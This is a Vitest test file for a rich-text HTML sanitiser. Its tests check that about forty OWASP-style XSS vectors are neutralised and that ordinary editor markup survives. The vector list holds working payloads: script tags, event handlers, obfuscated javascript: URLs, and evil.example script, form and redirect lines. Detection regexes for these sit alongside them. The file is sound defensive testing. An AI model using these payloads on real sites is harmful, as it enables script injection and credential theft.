import { describe, expect, it } from "vitest";
import { cleanStyle, safeHref, safeImageSrc, sanitizeRichHtml } from "@/lib/richtext/sanitize";
import { containsEditorHtml, isRichHtml } from "@/lib/richtext/detect";

// v1.114.0: the allowlist sanitiser. Every vector below must come out inert:
// no tag that runs script, no event handler, no javascript:/data:/vbscript:
// URL, no style that loads anything, no class or id.
const IMG = "/api/rich-images/" + "a".repeat(43);

function inert(html: string): void {
  const out = sanitizeRichHtml(html);
  expect(out).not.toMatch(/<\s*(script|style|iframe|object|embed|svg|math|form|meta|link|base|template|textarea|button|frame|audio|video)\b/i);
  expect(out).not.toMatch(/\son[a-z]+\s*=/i);
  expect(out).not.toMatch(/javascript:|vbscript:|data:/i);
  expect(out).not.toMatch(/expression\s*\(|url\s*\(|@import/i);
  expect(out).not.toMatch(/\s(class|id|srcset|formaction|xlink:href)\s*=/i);
}

describe("sanitizeRichHtml: XSS vectors (OWASP cheat sheet style)", () => {
  const vectors = [
    "<p>hi<script>alert(1)</script></p>",
    "<p><SCRIPT SRC=//evil.example/x.js></SCRIPT></p>",
    '<p><img src="x" onerror="alert(1)"></p>',
    "<p><img src=x onerror=alert(1)//></p>",
    '<p><a href="javascript:alert(1)">x</a></p>',
    '<p><a href="JaVaScRiPt:alert(1)">x</a></p>',
    '<p><a href="  javascript:alert(1)">x</a></p>',
    '<p><a href="jav&#x09;ascript:alert(1)">x</a></p>',
    '<p><a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a></p>',
    '<p><a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a></p>',
    '<p><a href="vbscript:msgbox(1)">x</a></p>',
    '<p><svg onload="alert(1)"><circle/></svg></p>',
    '<p><math><mi xlink:href="javascript:alert(1)">x</mi></math></p>',
    '<p><iframe src="https://evil.example"></iframe></p>',
    '<p><object data="x.swf"></object><embed src="x.swf"></p>',
    '<p style="background:url(javascript:alert(1))">x</p>',
    '<p style="width: expression(alert(1))">x</p>',
    '<p style="color: red; background-image: url(https://evil.example/t.png)">x</p>',
    "<style>@import 'https://evil.example/x.css';</style><p>x</p>",
    '<p><body onload="alert(1)">x</body></p>',
    '<p onclick="alert(1)" onmouseover="alert(2)">x</p>',
    '<div><form action="https://evil.example"><input name="password"><button formaction="javascript:alert(1)">go</button></form></div>',
    '<p><meta http-equiv="refresh" content="0;url=https://evil.example"></p>',
    '<p><base href="https://evil.example/"></p>',
    '<p><link rel="stylesheet" href="https://evil.example/x.css"></p>',
    '<p><img src="data:image/png;base64,iVBORw0KGgo="></p>',
    '<p><img src="https://evil.example/track.gif"></p>',
    '<p><img srcset="https://evil.example/a.png 1x" src="x"></p>',
    "<p><<script>script>alert(1)<</script>/script></p>",
    '<p><a href="https://ok.example" onclick="alert(1)">x</a></p>',
    '<p class="btn-primary" id="main">x</p>',
    "<p><!--<script>alert(1)</script>--></p>",
    '<p><![CDATA[<script>alert(1)</script>]]></p>',
    '<p><template><script>alert(1)</script></template></p>',
    '<p><noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript></p>',
    '<p><textarea><img src=x onerror=alert(1)></textarea></p>',
    '<p><video><source onerror="alert(1)"></video><audio src=x onerror=alert(1)></p>',
    '<p><details open ontoggle="alert(1)">x</details></p>',
    '<p><span style="font-family: \'x\';} body {background: url(x)">x</span></p>',
  ];
  for (const vector of vectors) {
    it(`neutralises ${vector.slice(0, 60)}`, () => inert(vector));
  }

  it("escapes text and attribute values (nothing raw is copied through)", () => {
    const out = sanitizeRichHtml('<p title="x">a &lt;b&gt; &amp; "c"</p><p><a href="https://ok.example/?a=1&amp;b=2">link</a><a href="https://ok.example/&quot;onmouseover=&quot;x">bad</a></p>');
    expect(out).toContain("a &lt;b&gt; &amp;");
    expect(out).not.toContain("<b>");
    expect(out).toContain('href="https://ok.example/?a=1&amp;b=2"');
    // A quote inside a URL is refused (the words stay, the link goes).
    expect(out).not.toContain("onmouseover");
  });

  it("drops dangerous elements together with their content", () => {
    expect(sanitizeRichHtml("<p>a<script>secret()</script>b</p>")).toBe("<p>ab</p>");
    expect(sanitizeRichHtml("<p>a<style>p{}</style>b</p>")).toBe("<p>ab</p>");
  });

  it("unwraps unknown but harmless elements, keeping their words", () => {
    const out = sanitizeRichHtml('<p><font color="red">red</font> <center>mid</center><o:p>word</o:p></p>');
    expect(out).toContain("red");
    expect(out).toContain("mid");
    expect(out).toContain("word");
    expect(out).not.toMatch(/<font|<center|<o:p/i);
  });

  it("bounds nesting depth", () => {
    const deep = "<div>".repeat(200) + "x" + "</div>".repeat(200);
    const out = sanitizeRichHtml(deep);
    expect((out.match(/<div>/g) ?? []).length).toBeLessThanOrEqual(41);
  });
});

describe("sanitizeRichHtml: what the editor writes survives", () => {
  it("keeps marks, headings, lists, checklists, quotes, rules and tables", () => {
    const html = [
      '<h2 style="text-align: center">Title</h2>',
      '<p style="line-height: 1.5; margin-bottom: 12px"><strong>b</strong> <em>i</em> <u>u</u> <s>s</s> <sup>2</sup> <sub>3</sub> <code>c</code></p>',
      '<p><span style="color: #c00000; font-family: Calibri, sans-serif; font-size: 14pt">styled</span> <mark data-color="#ffff00" style="background-color: #ffff00">hi</mark></p>',
      '<ul style="list-style-type: square"><li><p>one</p></li></ul>',
      '<ol start="3" type="A"><li><p>three</p></li></ol>',
      '<ul data-type="taskList"><li data-type="taskItem" data-checked="true"><label><input type="checkbox" checked><span></span></label><div><p>done</p></div></li></ul>',
      "<blockquote><p>quote</p></blockquote>",
      '<hr style="border-top-style: dashed">',
      '<table style="width: 100%"><tbody><tr><th colspan="2" style="background-color: #1f3864; padding: 6px; vertical-align: middle">H</th></tr><tr><td colwidth="120">a</td><td>b</td></tr></tbody></table>',
    ].join("");
    const out = sanitizeRichHtml(html);
    for (const piece of ["<h2", "text-align: center", "<strong>b</strong>", "<em>i</em>", "<u>u</u>", "<s>s</s>", "<sup>2</sup>", "<sub>3</sub>", "color: #c00000", "font-size: 14pt", "<mark", 'start="3"', 'type="A"', "list-style-type: square", 'data-type="taskItem"', "<blockquote>", "border-top-style: dashed", 'colspan="2"', "background-color: #1f3864", "vertical-align: middle", "<table"]) {
      expect(out).toContain(piece);
    }
    expect(out).toMatch(/<input[^>]*disabled/);
  });

  it("keeps mentions with their token", () => {
    const out = sanitizeRichHtml('<p><span data-type="mention" data-id="5" data-label="Asha" data-mention="@[Asha](user:5)">@Asha</span> hi</p>');
    expect(out).toContain('data-mention="@[Asha](user:5)"');
  });

  it("forces safe link attributes", () => {
    const out = sanitizeRichHtml('<p><a href="https://example.com" target="_top" rel="opener">x</a> <a href="mailto:a@example.com">m</a></p>');
    expect(out).toContain('rel="noopener noreferrer nofollow"');
    expect(out).not.toContain('target="_top"');
    expect(out).toContain('href="mailto:a@example.com"');
  });

  it("keeps only the app's own uploaded pictures", () => {
    const out = sanitizeRichHtml(`<p><img src="${IMG}" alt="chart" width="300"></p>`);
    expect(out).toContain(`src="${IMG}"`);
    expect(out).toContain('alt="chart"');
    expect(sanitizeRichHtml('<p><img src="https://example.com/a.png"></p>')).not.toContain("<img");
  });
});

describe("URL and CSS checks", () => {
  it("safeHref", () => {
    expect(safeHref("https://example.com/a?b=c")).toBe("https://example.com/a?b=c");
    expect(safeHref("mailto:x@example.com")).toBe("mailto:x@example.com");
    expect(safeHref("javascript:alert(1)")).toBeNull();
    expect(safeHref("data:text/html,x")).toBeNull();
    expect(safeHref("/relative")).toBeNull();
    expect(safeHref("ftp://example.com")).toBeNull();
  });
  it("safeImageSrc", () => {
    expect(safeImageSrc(IMG)).toBe(IMG);
    expect(safeImageSrc("/api/rich-images/short")).toBeNull();
    expect(safeImageSrc(`${IMG}?x=1`)).toBeNull();
    expect(safeImageSrc("https://example.com/a.png")).toBeNull();
  });
  it("cleanStyle keeps known properties with strict values only", () => {
    expect(cleanStyle("color: red; text-align: center")).toContain("color: red");
    expect(cleanStyle("position: fixed; top: 0")).toBe("");
    expect(cleanStyle("color: red; background: url(x)")).toBe("color: red");
    expect(cleanStyle("width: expression(alert(1))")).toBe("");
    expect(cleanStyle("font-family: Arial; behavior: url(x.htc)")).toBe("font-family: Arial");
  });
});

describe("detect", () => {
  it("rich values start with a block tag; plain values never do", () => {
    expect(isRichHtml("<p>x</p>")).toBe(true);
    expect(isRichHtml("  <TABLE><tr><td>x</td></tr></TABLE>")).toBe(true);
    expect(isRichHtml("**bold** and @[Asha](user:5)")).toBe(false);
    expect(isRichHtml("<pending> fix later")).toBe(false);
    expect(isRichHtml("a < b and c > d")).toBe(false);
    expect(isRichHtml(null)).toBe(false);
  });
  it("containsEditorHtml spots a rich value inside a composed line", () => {
    expect(containsEditorHtml("Comment: <p>hi</p>")).toBe(true);
    expect(containsEditorHtml("3 < 4 > 2")).toBe(false);
  });
});
